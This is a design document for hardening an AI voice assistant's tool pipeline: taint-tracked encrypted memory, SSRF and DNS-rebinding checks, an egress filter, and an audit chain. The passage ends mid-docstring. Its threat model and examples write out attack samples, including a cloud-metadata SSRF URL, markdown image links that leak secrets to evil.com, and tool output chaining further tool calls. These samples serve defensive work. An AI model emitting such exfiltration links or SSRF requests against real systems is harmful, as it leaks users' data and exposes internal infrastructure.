# Technical Design Document: Security Hardening Fixes

## Overview

This design document addresses seven critical security vulnerabilities (gaps 8-15) identified in the voice assistant system. These fixes are essential for production deployment and address fundamental weaknesses in language support, memory security, SSRF prevention, egress filtering, audit integrity, friction calculation, and autonomous action control.

### Design Goals

1. **Language Support**: Restore Tamil voice transcription using browser SpeechRecognition API with proper confidence scoring
2. **Memory Security**: Enforce provenance gates with AES-GCM AAD binding to prevent taint relabeling and ciphertext swapping
3. **SSRF Prevention**: Complete IP range blocking including IPv6, DNS rebinding protection, and port allowlisting
4. **Egress Precision**: Smart redaction instead of blanket blocking, with punctuation handling and full URL scanning
5. **Audit Integrity**: Complete field hashing, tail deletion detection, sensitive argument redaction, and connection safety
6. **Friction Accuracy**: Correct floating-point arithmetic for tier-based delays
7. **Origin Enforcement**: Route TOOL_DERIVED origin to authorization checks to block autonomous tool chains

### Threat Model

**Attack Scenarios Prevented**:

1. **Tamil Audio Bypass** (Gap 8): Attacker sends non-English audio expecting exception, system now transcribes locally
2. **Taint Relabeling** (Gap 9): Attacker attempts to downgrade TOOL_TAINTED to USER_TEXT, provenance gate blocks
3. **Ciphertext Swap** (Gap 9): Attacker swaps encrypted memory values, AAD verification detects mismatch
4. **IPv6 Metadata Access** (Gap 10): Attacker uses `::ffff:169.254.169.254` to bypass IPv4 filter, now blocked
5. **DNS Rebinding** (Gap 10): Attacker DNS resolves to public IP then changes to private IP, re-validation prevents
6. **Phone Number False Positive** (Gap 11): User shares phone with period, previous filter blocked entire message, now allows
7. **URL Path Exfiltration** (Gap 11): Attacker embeds secret in URL path (not query param), full URL scan detects
8. **Audit Log Tampering** (Gap 12): Attacker modifies timestamp but not data_blob, full field hashing detects
9. **Audit Tail Deletion** (Gap 12): Attacker deletes last N entries, tail detection compares expected vs actual
10. **Friction Bypass** (Gap 13): Tier 1 user gets tier 1.0 multiplier due to integer math, float arithmetic fixes
11. **Autonomous Chain** (Gap 14): Tool output triggers second tool without user request, TOOL_DERIVED routing blocks

## Architecture

### High-Level Security Flow

```mermaid
graph TB
    User[User: Tamil Audio]
    Browser[Browser SpeechRecognition]
    VA[Voice API]
    Memory[Memory System]
    PG[Provenance Gate]
    Crypto[AES-GCM + AAD]
    Tool[Tool Executor]
    SSRF[SSRF Validator]
    Egress[Egress Filter]
    Audit[Audit Chain]
    Friction[Friction System]
    Origin[Origin Tracker]
    
    User -->|Tamil Speech| Browser
    Browser -->|ta-IN config| VA
    VA -->|confidence=recognition.confidence| Memory
    
    Tool -->|write request| PG
    PG -->|authorized| Memory
    Memory -->|encrypt| Crypto
    Crypto -->|ciphertext + AAD| Memory
    
    Tool -->|URL fetch| SSRF
    SSRF -->|validate IP, port, DNS| Tool
    
    Tool -->|response| Egress
    Egress -->|redact sensitive| User
    
    Tool -->|action| Audit
    Audit -->|hash all fields| Audit
    
    Tool -->|tier + base_delay| Friction
    Friction -->|delay = base × tier × 1.5| Tool
    
    Tool -->|second tool call| Origin
    Origin -->|TOOL_DERIVED| PG
    PG -->|block: no user request| Tool
```

### Data Flow: Memory Write with Provenance

```mermaid
sequenceDiagram
    participant Tool
    participant ProvenanceGate
    participant MemorySystem
    participant AES-GCM
    participant Database
    
    Tool->>ProvenanceGate: write(key="contact", value="alice@example.com", taint=TOOL_TAINTED)
    ProvenanceGate->>ProvenanceGate: check caller authority for TOOL_TAINTED
    ProvenanceGate->>MemorySystem: authorized write
    MemorySystem->>AES-GCM: encrypt(value, AAD={session_id, key_id, taint})
    AES-GCM->>MemorySystem: ciphertext + tag
    MemorySystem->>Database: INSERT OR FAIL (key, ciphertext, session_id, key_id)
    Note over Database: Taint stored ONLY in AAD, not plaintext
    Database->>MemorySystem: success
    MemorySystem->>Tool: write complete
```

### Data Flow: SSRF Validation with DNS Rebinding Protection

```mermaid
sequenceDiagram
    participant Tool
    participant SSRFValidator
    participant DNS
    participant Connection
    
    Tool->>SSRFValidator: validate("http://evil.com/data")
    SSRFValidator->>DNS: resolve evil.com
    DNS->>SSRFValidator: 203.0.113.5
    SSRFValidator->>SSRFValidator: check 203.0.113.5 against blocked ranges
    SSRFValidator->>SSRFValidator: check port 80 against allowlist
    SSRFValidator->>Tool: validation passed, resolved_ip=203.0.113.5
    Tool->>Connection: connect to evil.com
    Connection->>DNS: re-resolve evil.com
    DNS->>Connection: 169.254.169.254 (rebinding attack!)
    Connection->>Connection: compare 169.254.169.254 != 203.0.113.5
    Connection->>Tool: ERROR: DNS rebinding detected
```

## Components and Interfaces

### 1. Voice API with Browser SpeechRecognition Integration

**Purpose**: Transcribe Tamil (and other non-English) audio locally using the browser's native Web Speech API, eliminating third-party audio transmission and fixing the Tamil regression.

**Interface**:

```python
from dataclasses import dataclass
from typing import Optional
from enum import Enum

class Language(Enum):
    ENGLISH = "en-US"
    TAMIL = "ta-IN"
    HINDI = "hi-IN"

@dataclass
class TranscriptionRecord:
    text: str
    confidence: float  # From recognition.confidence, not hardcoded 0.85
    language: Language
    language_probability: float  # Actual confidence, not forced to ~1.0

class VoiceAPI:
    """
    Abstraction layer for speech-to-text using browser SpeechRecognition.
    Processes all audio locally without external API calls.
    """
    
    def __init__(self, default_language: Language = Language.ENGLISH):
        self.default_language = default_language
        self.confidence_threshold = {
            Language.ENGLISH: 0.70,
            Language.TAMIL: 0.55,
            Language.HINDI: 0.55
        }
    
    async def transcribe_audio(
        self, 
        audio_blob: bytes, 
        language: Optional[Language] = None
    ) -> TranscriptionRecord:
        """
        Transcribes audio using browser SpeechRecognition API.
        
        Args:
            audio_blob: Audio data in browser-supported format (Blob)
            language: Target language (defaults to self.default_language)
        
        Returns:
            TranscriptionRecord with actual confidence from recognition engine
        
        Implementation:
            1. Configure SpeechRecognition with language code (e.g., "ta-IN")
            2. Start recognition
            3. Wait for 'result' event
            4. Extract recognition.confidence (browser-provided)
            5. Return TranscriptionRecord with actual confidence
        """
        lang = language or self.default_language
        
        # JavaScript interop (conceptual - actual implementation depends on framework)
        # In practice, this would call a browser API via WebAssembly or JavaScript bridge
        recognition_result = await self._call_browser_api(audio_blob, lang.value)
        
        # Extract actual confidence from recognition result
        confidence = recognition_result['confidence']  # From recognition.confidence property
        text = recognition_result['transcript']
        
        # language_probability is the actual confidence, not forced to ~1.0
        return TranscriptionRecord(
            text=text,
            confidence=confidence,
            language=lang,
            language_probability=confidence  # Same as confidence for explicit language
        )
    
    def should_trigger_readback(self, record: TranscriptionRecord) -> bool:
        """
        Determines if confidence is below threshold for read-back confirmation.
        
        Args:
            record: TranscriptionRecord to check
        
        Returns:
            True if confidence < language-specific threshold
        """
        threshold = self.confidence_threshold[record.language]
        return record.confidence < threshold
    
    async def _call_browser_api(self, audio_blob: bytes, lang_code: str) -> dict:
        """
        Calls browser SpeechRecognition API via JavaScript interop.
        
        Conceptual JavaScript implementation:
        
        ```javascript
        const recognition = new webkitSpeechRecognition();
        recognition.lang = lang_code;  // "ta-IN" for Tamil
        recognition.interimResults = false;
        recognition.maxAlternatives = 1;
        
        return new Promise((resolve, reject) => {
            recognition.onresult = (event) => {
                const result = event.results[0][0];
                resolve({
                    transcript: result.transcript,
                    confidence: result.confidence  // Actual confidence from browser
                });
            };
            recognition.onerror = (event) => reject(event.error);
            recognition.start();
        });
        ```
        """
        pass
```

**Configuration File** (`config/voice_config.yaml`):

```yaml
voice:
  default_language: en-US
  supported_languages:
    - code: en-US
      name: English
      confidence_threshold: 0.70
    - code: ta-IN
      name: Tamil
      confidence_threshold: 0.55
    - code: hi-IN
      name: Hindi
      confidence_threshold: 0.55
  
  # Read-back prompt settings
  readback:
    enabled: true
    prompt_template: "I heard: {text}. Is that correct?"
```

**Key Fix**: Previous system raised exception for non-English audio. New system configures `SpeechRecognition.lang` to target language and uses actual `recognition.confidence` value instead of hardcoded 0.85.

**Attack Scenario Prevented**:
- **Before**: Attacker sends Tamil audio → Exception → System bypassed
- **After**: Attacker sends Tamil audio → Browser transcribes with `ta-IN` → Confidence checked → Read-back if low confidence

### 2. Memory System with Provenance Protection and AES-GCM AAD

**Purpose**: Enforce provenance rules at write time and bind taint labels cryptographically to ciphertext using AES-GCM Additional Authenticated Data (AAD).

**Interface**:

```python
import os
import base64
import sqlite3
from enum import Enum
from dataclasses import dataclass
from typing import Optional, Dict
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from cryptography.hazmat.backends import default_backend

class TaintLabel(Enum):
    USER_TEXT = "user_text"
    TOOL_TAINTED = "tool_tainted"
    TOOL_DERIVED = "tool_derived"

@dataclass
class MemoryEntry:
    key: str
    value: str
    taint: TaintLabel
    session_id: str
    encryption_key_id: int

class ProvenanceGate:
    """
    Validates write operations against provenance rules.
    Prevents unauthorized taint label changes.
    """
    
    def __init__(self):
        # Define which callers can write which taint labels
        self.write_authority = {
            'user_input_handler': [TaintLabel.USER_TEXT],
            'tool_executor': [TaintLabel.TOOL_TAINTED, TaintLabel.TOOL_DERIVED],
            'system': [TaintLabel.USER_TEXT, TaintLabel.TOOL_TAINTED, TaintLabel.TOOL_DERIVED]
        }
    
    def authorize_write(self, caller: str, taint: TaintLabel) -> bool:
        """
        Checks if caller has authority to write the given taint label.
        
        Args:
            caller: Component attempting write
            taint: Taint label to write
        
        Returns:
            True if authorized, False otherwise
        """
        return taint in self.write_authority.get(caller, [])

class MemorySystem:
    """
    Encrypted key-value storage with provenance protection.
    Uses AES-GCM with AAD to bind taint labels to ciphertext.
    """
    
    def __init__(self, db_path: str, provenance_gate: ProvenanceGate):
        self.db_path = db_path
        self.provenance_gate = provenance_gate
        
        # Load encryption key from environment
        key_b64 = os.environ.get('MEMORY_ENCRYPTION_KEY')
        if not key_b64:
            raise ValueError("MEMORY_ENCRYPTION_KEY environment variable not set")
        
        try:
            key_bytes = base64.b64decode(key_b64)
            if len(key_bytes) != 32:
                raise ValueError("MEMORY_ENCRYPTION_KEY must be 32 bytes (256 bits)")
            self.aesgcm = AESGCM(key_bytes)
            self.encryption_key_id = 1  # Version for key rotation support
        except Exception as e:
            raise ValueError(f"Invalid MEMORY_ENCRYPTION_KEY: {e}")
        
        self._init_db()
    
    def _init_db(self):
        """Initialize database schema."""
        conn = sqlite3.connect(self.db_path)
        conn.execute('''
            CREATE TABLE IF NOT EXISTS memory (
                key TEXT PRIMARY KEY,
                ciphertext BLOB NOT NULL,
                nonce BLOB NOT NULL,
                tag BLOB NOT NULL,
                session_id TEXT NOT NULL,
                encryption_key_id INTEGER NOT NULL
            )
        ''')
        conn.commit()
        conn.close()
    
    def write(
        self, 
        caller: str,
        key: str, 
        value: str, 
        taint: TaintLabel,
        session_id: str
    ) -> None:
        """
        Writes an encrypted memory entry with provenance validation.
        
        Args:
            caller: Component performing write
            key: Memory key
            value: Value to store
            taint: Taint label for this value
            session_id: User session identifier
        
        Raises:
            PermissionError: If caller lacks authority for this taint label
            ValueError: If key already exists (INSERT OR FAIL)
        """
        # Provenance gate check
        if not self.provenance_gate.authorize_write(caller, taint):
            raise PermissionError(f"Caller '{caller}' not authorized to write {taint}")
        
        # Prepare AAD (Additional Authenticated Data)
        # Format: session_id||encryption_key_id||taint_label
        aad = f"{session_id}||{self.encryption_key_id}||{taint.value}".encode('utf-8')
        
        # Generate random nonce (12 bytes for GCM)
        nonce = os.urandom(12)
        
        # Encrypt value with AAD
        ciphertext_and_tag = self.aesgcm.encrypt(nonce, value.encode('utf-8'), aad)
        # AES-GCM returns ciphertext || tag (last 16 bytes are tag)
        ciphertext = ciphertext_and_tag[:-16]
        tag = ciphertext_and_tag[-16:]
        
        # Store with INSERT OR FAIL to prevent silent overwrites
        conn = sqlite3.connect(self.db_path)
        try:
            conn.execute('''
                INSERT INTO memory (key, ciphertext, nonce, tag, session_id, encryption_key_id)
                VALUES (?, ?, ?, ?, ?, ?)
            ''', (key, ciphertext, nonce, tag, session_id, self.encryption_key_id))
            conn.commit()
        except sqlite3.IntegrityError:
            raise ValueError(f"Key '{key}' already exists. Use update() to modify.")
        finally:
            conn.close()
    
    def read(
        self, 
        key: str, 
        session_id: str,
        expected_taint: TaintLabel
    ) -> Optional[MemoryEntry]:
        """
        Reads and decrypts a memory entry, verifying AAD.
        
        Args:
            key: Memory key
            session_id: User session identifier
            expected_taint: Expected taint label (for AAD verification)
        
        Returns:
            MemoryEntry if found and AAD verification succeeds, None otherwise
        
        Raises:
            SecurityError: If AAD verification fails (tamper detected)
        """
        conn = sqlite3.connect(self.db_path)
        cursor = conn.execute('''
            SELECT ciphertext, nonce, tag, session_id, encryption_key_id
            FROM memory
            WHERE key = ?
        ''', (key,))
        row = cursor.fetchone()
        conn.close()
        
        if not row:
            return None
        
        ciphertext, nonce, tag, stored_session_id, stored_key_id = row
        
        # Reconstruct AAD
        aad = f"{stored_session_id}||{stored_key_id}||{expected_taint.value}".encode('utf-8')
        
        # Decrypt and verify AAD
        try:
            ciphertext_and_tag = ciphertext + tag
            plaintext = self.aesgcm.decrypt(nonce, ciphertext_and_tag, aad)
            
            return MemoryEntry(
                key=key,
                value=plaintext.decode('utf-8'),
                taint=expected_taint,
                session_id=stored_session_id,
                encryption_key_id=stored_key_id
            )
        except Exception as e:
            # AAD verification failed or decryption error
            raise SecurityError(f"AAD verification failed for key '{key}': {e}")

class SecurityError(Exception):
    """Raised when security validation fails."""
    pass
```

**Key Protections**:

1. **Provenance Gate**: Checks caller authority before allowing write with specific taint label
2. **INSERT OR FAIL**: Prevents silent overwrites of existing entries (no INSERT OR REPLACE)
3. **AAD Binding**: Taint label is included in AAD, cryptographically bound to ciphertext
4. **No Plaintext Taint**: Taint label stored ONLY in AAD, not in database as plaintext column
5. **AAD Verification**: Read operations reconstruct AAD and verify during decryption

**Attack Scenarios Prevented**:

- **Taint Relabeling**: Attacker calls `write(key="secret", taint=USER_TEXT)` where existing entry is TOOL_TAINTED → Provenance gate rejects
- **Ciphertext Swap**: Attacker swaps ciphertext of two entries with different taint labels → AAD verification fails on read
- **Taint Downgrade**: Attacker modifies database to change TOOL_TAINTED to USER_TEXT → AAD mismatch detected during decryption

**Configuration** (`config/memory_config.yaml`):

```yaml
memory:
  encryption:
    key_env_var: MEMORY_ENCRYPTION_KEY
    algorithm: AES-GCM-256
    nonce_size_bytes: 12
    key_rotation:
      enabled: true
      re_encrypt_on_rotation: true
  
  provenance:
    enabled: true
    write_authority:
      user_input_handler:
        - USER_TEXT
      tool_executor:
        - TOOL_TAINTED
        - TOOL_DERIVED
      system:
        - USER_TEXT
        - TOOL_TAINTED
        - TOOL_DERIVED
```

### 3. Complete SSRF Validator

**Purpose**: Block all private network ranges (IPv4 and IPv6), prevent DNS rebinding attacks, and enforce port allowlisting.

**Interface**:

```python
import socket
import ipaddress
from typing import List, Set
from urllib.parse import urlparse
from enum import Enum

class SSRFViolation(Enum):
    BLOCKED_IP_RANGE = "blocked_ip_range"
    BLOCKED_PORT = "blocked_port"
    BLOCKED_SCHEME = "blocked_scheme"
    DNS_REBINDING = "dns_rebinding"
    RESOLUTION_FAILURE = "resolution_failure"

class SSRFValidator:
    """
    Validates URLs to prevent Server-Side Request Forgery.
    Blocks private networks, cloud metadata, and DNS rebinding.
    """
    
    # Complete list of blocked IP ranges
    BLOCKED_IP_RANGES = [
        # IPv4 private networks (RFC 1918)
        ipaddress.ip_network('10.0.0.0/8'),
        ipaddress.ip_network('172.16.0.0/12'),
        ipaddress.ip_network('192.168.0.0/16'),
        
        # IPv4 loopback (RFC 1122)
        ipaddress.ip_network('127.0.0.0/8'),
        
        # IPv4 link-local (RFC 3927) - AWS/Azure/GCP metadata
        ipaddress.ip_network('169.254.0.0/16'),
        
        # IPv4 carrier-grade NAT (RFC 6598)
        ipaddress.ip_network('100.64.0.0/10'),
        
        # IPv4 unspecified
        ipaddress.ip_network('0.0.0.0/32'),
        
        # IPv6 loopback (RFC 4291)
        ipaddress.ip_network('::1/128'),
        
        # IPv6 unspecified
        ipaddress.ip_network('::/128'),
        
        # IPv6 unique local addresses (RFC 4193)
        ipaddress.ip_network('fc00::/7'),
        
        # IPv6 link-local (RFC 4291)
        ipaddress.ip_network('fe80::/10'),
        
        # IPv6-mapped IPv4 addresses (::ffff:0:0/96)
        # Note: This requires special handling in _check_ipv6_mapped_ipv4
    ]
    
    # Port allowlist (only HTTP/HTTPS)
    ALLOWED_PORTS = {80, 443}
    
    # Allowed schemes
    ALLOWED_SCHEMES = {'http', 'https'}
    
    def __init__(self):
        self.dns_cache: dict = {}  # For DNS rebinding detection
    
    def validate_url(self, url: str) -> None:
        """
        Validates a URL before allowing fetch.
        
        Args:
            url: URL to validate
        
        Raises:
            ValueError: If URL targets a blocked resource
        """
        parsed = urlparse(url)
        
        # Check scheme
        if parsed.scheme not in self.ALLOWED_SCHEMES:
            raise ValueError(f"Blocked scheme: {parsed.scheme} (violation: {SSRFViolation.BLOCKED_SCHEME.value})")
        
        # Check port
        port = parsed.port or (443 if parsed.scheme == 'https' else 80)
        if port not in self.ALLOWED_PORTS:
            raise ValueError(f"Blocked port: {port} (violation: {SSRFViolation.BLOCKED_PORT.value})")
        
        # Resolve and check IP
        hostname = parsed.hostname
        if not hostname:
            raise ValueError("Invalid URL: missing hostname")
        
        resolved_ips = self._resolve_hostname(hostname)
        self._check_ips(resolved_ips, hostname)
        
        # Cache resolved IPs for DNS rebinding check
        self.dns_cache[hostname] = resolved_ips
    
    def validate_redirect(self, location: str, original_hostname: str) -> None:
        """
        Validates a redirect Location header.
        Re-runs full validation and checks for DNS rebinding.
        
        Args:
            location: Location header value from HTTP redirect
            original_hostname: Hostname from original request
        
        Raises:
            ValueError: If redirect target is blocked or DNS rebinding detected
        """
        # Full validation on redirect target
        self.validate_url(location)
        
        # Check for DNS rebinding on original hostname
        parsed = urlparse(location)
        redirect_hostname = parsed.hostname
        
        if redirect_hostname == original_hostname:
            # Same hostname - check if DNS resolution changed
            original_ips = self.dns_cache.get(original_hostname, [])
            current_ips = self._resolve_hostname(original_hostname)
            
            if set(original_ips) != set(current_ips):
                raise ValueError(
                    f"DNS rebinding detected: {original_hostname} resolved to {original_ips} "
                    f"initially, but now resolves to {current_ips} (violation: {SSRFViolation.DNS_REBINDING.value})"
                )
    
    def validate_at_connection(self, hostname: str) -> None:
        """
        Validates DNS resolution at connection time.
        Should be called immediately before establishing connection.
        
        Args:
            hostname: Hostname to validate
        
        Raises:
            ValueError: If DNS resolution changed (rebinding attack)
        """
        expected_ips = self.dns_cache.get(hostname, [])
        current_ips = self._resolve_hostname(hostname)
        
        if set(expected_ips) != set(current_ips):
            raise ValueError(
                f"DNS rebinding detected at connection time: {hostname} changed from "
                f"{expected_ips} to {current_ips} (violation: {SSRFViolation.DNS_REBINDING.value})"
            )
    
    def _resolve_hostname(self, hostname: str) -> List[str]:
        """
        Resolves hostname to IP addresses.
        
        Args:
            hostname: Hostname to resolve
        
        Returns:
            List of IP address strings
        
        Raises:
            ValueError: If resolution fails
        """
        try:
            addr_info = socket.getaddrinfo(hostname, None, family=socket.AF_UNSPEC)
            ips = list(set(sockaddr[0] for _, _, _, _, sockaddr in addr_info))
            return ips
        except socket.gaierror as e:
            raise ValueError(
                f"DNS resolution failed for {hostname}: {e} "
                f"(violation: {SSRFViolation.RESOLUTION_FAILURE.value})"
            )
    
    def _check_ips(self, ips: List[str], hostname: str) -> None:
        """
        Checks if any resolved IP is in a blocked range.
        
        Args:
            ips: List of IP address strings
            hostname: Hostname being checked (for error messages)
        
        Raises:
            ValueError: If any IP is blocked
        """
        for ip_str in ips:
            ip = ipaddress.ip_address(ip_str)
            
            # Check IPv6-mapped IPv4 addresses (::ffff:a.b.c.d)
            if isinstance(ip, ipaddress.IPv6Address) and ip.ipv4_mapped:
                # Extract IPv4 address and check
                ipv4 = ip.ipv4_mapped
                self._check_single_ip(ipv4, hostname)
            
            # Check regular IP
            self._check_single_ip(ip, hostname)
    
    def _check_single_ip(self, ip: ipaddress._BaseAddress, hostname: str) -> None:
        """
        Checks a single IP address against blocked ranges.
        
        Args:
            ip: IP address object
            hostname: Hostname being checked (for error messages)
        
        Raises:
            ValueError: If IP is in a blocked range
        """
        for blocked_range in self.BLOCKED_IP_RANGES:
            if ip in blocked_range:
                raise ValueError(
                    f"Blocked IP range: {hostname} resolved to {ip} which is in {blocked_range} "
                    f"(violation: {SSRFViolation.BLOCKED_IP_RANGE.value})"
                )
```

**DNS Rebinding Protection Flow**:

1. **Initial Validation**: `validate_url()` resolves hostname and caches IPs
2. **Redirect Validation**: `validate_redirect()` re-validates target and checks if original hostname IPs changed
3. **Connection Validation**: `validate_at_connection()` checks IPs again immediately before connect

**Attack Scenarios Prevented**:

- **IPv6 Metadata Access**: Attacker uses `http://[::ffff:169.254.169.254]/latest/meta-data` → Blocked by IPv6-mapped IPv4 check
- **Carrier-Grade NAT**: Attacker targets `100.64.0.1` → Blocked by 100.64.0.0/10 range
- **DNS Rebinding**: 
  1. Initial resolution: `evil.com` → `203.0.113.5` (public IP, passes)
  2. TTL expires
  3. Redirect to `http://evil.com/internal`
  4. Re-resolution: `evil.com` → `169.254.169.254` (metadata IP)
  5. `validate_redirect()` detects IP change → Blocked

**Configuration** (`config/ssrf_config.yaml`):

```yaml
ssrf:
  validation:
    enabled: true
    allowed_schemes:
      - http
      - https
    allowed_ports:
      - 80
      - 443
    
    blocked_ip_ranges:
      # IPv4
      - 10.0.0.0/8
      - 172.16.0.0/12
      - 192.168.0.0/16
      - 127.0.0.0/8
      - 169.254.0.0/16
      - 100.64.0.0/10
      - 0.0.0.0/32
      
      # IPv6
      - ::1/128
      - ::/128
      - fc00::/7
      - fe80::/10
    
    dns_rebinding_protection:
      enabled: true
      check_at_redirect: true
      check_at_connection: true
      cache_ttl_seconds: 300
```

### 4. Smart Egress Filter with Redaction

**Purpose**: Redact sensitive portions of responses instead of blocking entire messages. Handle punctuation edge cases and scan full URLs including paths.

**Interface**:

```python
import re
from typing import Optional, Dict, List
from dataclasses import dataclass
from urllib.parse import urlparse, unquote

@dataclass
class RedactionResult:
    filtered_text: str
    redactions: List[str]  # List of what was redacted
    blocked: bool  # True if entire message should be blocked

class EgressFilter:
    """
    Scans outbound responses for sensitive information.
    Redacts sensitive portions instead of blocking entire messages.
    """
    
    # Phone pattern: 7+ digits, allowing separators, but not matching dates/currency
    PHONE_PATTERN = re.compile(
        r'(?<!\d)'  # Not preceded by digit
        r'(\d[\s\-\.\(\)]?){7,}'  # 7+ digits with optional separators
        r'(?!\d)'  # Not followed by digit
    )
    
    # Date patterns to exclude from phone detection
    DATE_PATTERNS = [
        re.compile(r'\d{4}-\d{2}-\d{2}'),  # YYYY-MM-DD
        re.compile(r'\d{2}/\d{2}/\d{4}'),  # MM/DD/YYYY
        re.compile(r'\d{2}/\d{2}/\d{2}'),  # MM/DD/YY
    ]
    
    # Currency pattern to exclude from phone detection
    CURRENCY_PATTERN = re.compile(r'\$[\d,]+\.\d{2}')
    
    # Email pattern
    EMAIL_PATTERN = re.compile(r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b')
    
    # Markdown URL patterns
    MARKDOWN_IMAGE_PATTERN = re.compile(r'!\[.*?\]\((https?://[^\)]+)\)')
    MARKDOWN_LINK_PATTERN = re.compile(r'(?<!!)\[.*?\]\((https?://[^\)]+)\)')
    
    def __init__(self):
        self.redaction_marker = "[REDACTED]"
    
    def filter_response(
        self, 
        response: str,
        context_window: Optional[str] = None,
        memory_values: Optional[Dict[str, str]] = None
    ) -> RedactionResult:
        """
        Filters outbound response for sensitive information.
        
        Args:
            response: Response text to filter
            context_window: User's input from current turn (for allowing echoes)
            memory_values: Current memory/context values (for exfiltration detection)
        
        Returns:
            RedactionResult with filtered text and redaction log
        """
        filtered = response
        redactions = []
        
        # Scan for phone numbers
        phone_result = self._filter_phones(filtered, context_window)
        filtered = phone_result.filtered_text
        redactions.extend(phone_result.redactions)
        
        # Scan for emails
        email_result = self._filter_emails(filtered, context_window)
        filtered = email_result.filtered_text
        redactions.extend(email_result.redactions)
        
        # Scan for URL exfiltration
        url_result = self._filter_urls(filtered, memory_values or {})
        if url_result.blocked:
            return RedactionResult(
                filtered_text="",
                redactions=redactions + url_result.redactions,
                blocked=True
            )
        filtered = url_result.filtered_text
        redactions.extend(url_result.redactions)
        
        return RedactionResult(
            filtered_text=filtered,
            redactions=redactions,
            blocked=False
        )
    
    def _filter_phones(self, text: str, context_window: Optional[str]) -> RedactionResult:
        """
        Filters phone numbers, allowing those that appeared in context window.
        Handles punctuation edge case (e.g., "555-123-4567." is valid).
        """
        filtered = text
        redactions = []
        
        for match in self.PHONE_PATTERN.finditer(text):
            phone_with_context = match.group(0)
            
            # Check if this is actually a date or currency
            if any(pattern.match(phone_with_context) for pattern in self.DATE_PATTERNS):
                continue
            if self.CURRENCY_PATTERN.match(phone_with_context):
                continue
            
            # Extract just the phone number, handling trailing punctuation
            phone = phone_with_context.rstrip('.!?,;:')
            
            # Allow if phone appeared in context window
            if context_window and self._normalize(phone) in self._normalize(context_window):
                continue
            
            # Redact
            filtered = filtered.replace(phone_with_context, self.redaction_marker, 1)
            redactions.append(f"phone:{phone}")
        
        return RedactionResult(filtered, redactions, False)
    
    def _filter_emails(self, text: str, context_window: Optional[str]) -> RedactionResult:
        """
        Filters email addresses, allowing those that appeared in context window.
        """
        filtered = text
        redactions = []
        
        for match in self.EMAIL_PATTERN.finditer(text):
            email = match.group(0)
            
            # Allow if email appeared in context window
            if context_window and self._normalize(email) in self._normalize(context_window):
                continue
            
            # Redact
            filtered = filtered.replace(email, self.redaction_marker, 1)
            redactions.append(f"email:{email}")
        
        return RedactionResult(filtered, redactions, False)
    
    def _filter_urls(self, text: str, memory_values: Dict[str, str]) -> RedactionResult:
        """
        Scans URLs in markdown patterns for memory value exfiltration.
        Checks entire URL (scheme, path, query, fragment), not just query params.
        """
        filtered = text
        redactions = []
        
        # Check both image and link patterns
        for pattern in [self.MARKDOWN_IMAGE_PATTERN, self.MARKDOWN_LINK_PATTERN]:
            for match in pattern.finditer(text):
                url = match.group(1)
                
                # Scan entire URL for memory values
                if self._url_contains_sensitive_data(url, memory_values):
                    # Block entire message (exfiltration attempt)
                    redactions.append(f"url_exfiltration:{url}")
                    return RedactionResult("", redactions, blocked=True)
        
        return RedactionResult(filtered, redactions, False)
    
    def _url_contains_sensitive_data(self, url: str, memory_values: Dict[str, str]) -> bool:
        """
        Checks if URL contains sensitive data from memory anywhere in the URL.
        Scans scheme, netloc, path, params, query, and fragment.
        """
        # Decode URL to handle percent-encoded data
        decoded_url = unquote(url)
        
        # Check if any memory value appears anywhere in the decoded URL
        for key, value in memory_values.items():
            if value and len(value) >= 4:  # Ignore very short values
                if value.lower() in decoded_url.lower():
                    return True
        
        return False
    
    def _normalize(self, text: str) -> str:
        """
        Normalizes text for context-window matching.
        Lowercases and collapses whitespace.
        """
        return ' '.join(text.lower().split())
```

**Key Improvements**:

1. **Redaction Instead of Blocking**: Replace sensitive portions with `[REDACTED]` marker
2. **Punctuation Handling**: Strip trailing punctuation before checking context window (e.g., "555-123-4567." → "555-123-4567")
3. **Full URL Scanning**: Decode and check entire URL (not just query params) for memory values
4. **Date/Currency Exclusion**: Exclude date formats (YYYY-MM-DD) and currency amounts from phone detection

**Attack Scenarios Prevented**:

- **Phone False Positive**: User says "My phone is 555-123-4567." → Previous filter blocked entire message → New filter allows (phone in context window)
- **URL Path Exfiltration**: Attacker embeds secret in path: `![img](https://evil.com/data/SECRET_TOKEN_HERE)` → Full URL scan detects → Message blocked
- **Percent-Encoded Exfiltration**: Attacker uses `![img](https://evil.com/?data=%53%45%43%52%45%54)` → URL decoding detects → Message blocked

**Configuration** (`config/egress_config.yaml`):

```yaml
egress:
  filtering:
    enabled: true
    redaction_marker: "[REDACTED]"
    
    phone:
      enabled: true
      min_digits: 7
      exclude_dates: true
      exclude_currency: true
      allow_context_window: true
    
    email:
      enabled: true
      allow_context_window: true
    
    url_exfiltration:
      enabled: true
      scan_entire_url: true
      decode_percent_encoding: true
      min_sensitive_value_length: 4
```

### 5. Secure Audit Chain with Full Field Hashing

**Purpose**: Hash all event fields (timestamp, event_type, session_id, data_blob), detect tail deletions, redact sensitive arguments, and prevent connection leaks.

**Interface**:

```python
import hmac
import hashlib
import json
import sqlite3
from typing import Dict, Optional, List
from datetime import datetime
from contextlib import contextmanager

class AuditChain:
    """
    Maintains a tamper-evident audit log using HMAC-based chaining.
    Hashes all fields and detects tail deletions.
    """
    
    def __init__(self, db_path: str, hmac_key: bytes):
        self.db_path = db_path
        self.hmac_key = hmac_key
        self.expected_next_id = None  # For tail deletion detection
        self._init_db()
    
    def _init_db(self):
        """Initialize audit log table."""
        with self._get_connection() as conn:
            conn.execute('''
                CREATE TABLE IF NOT EXISTS audit_log (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    timestamp TEXT NOT NULL,
                    event_type TEXT NOT NULL,
                    session_id TEXT NOT NULL,
                    data_blob TEXT NOT NULL,
                    prev_hash TEXT NOT NULL,
                    chain_hash TEXT NOT NULL
                )
            ''')
            conn.commit()
            
            # Initialize expected_next_id
            cursor = conn.execute('SELECT MAX(id) FROM audit_log')
            max_id = cursor.fetchone()[0]
            self.expected_next_id = (max_id + 1) if max_id else 1
    
    @contextmanager
    def _get_connection(self):
        """
        Context manager for database connections.
        Ensures connections are always closed, even on early returns.
        """
        conn = sqlite3.connect(self.db_path)
        try:
            yield conn
        finally:
            conn.close()
    
    def append(
        self, 
        event_type: str, 
        session_id: str, 
        data: Dict,
        redact_sensitive_args: bool = True
    ) -> str:
        """
        Appends an entry to the audit chain with full field hashing.
        
        Args:
            event_type: Type of event (e.g., "tool_call", "confirmation")
            session_id: User session identifier
            data: Event data as dictionary
            redact_sensitive_args: If True, redact sensitive arguments before logging
        
        Returns:
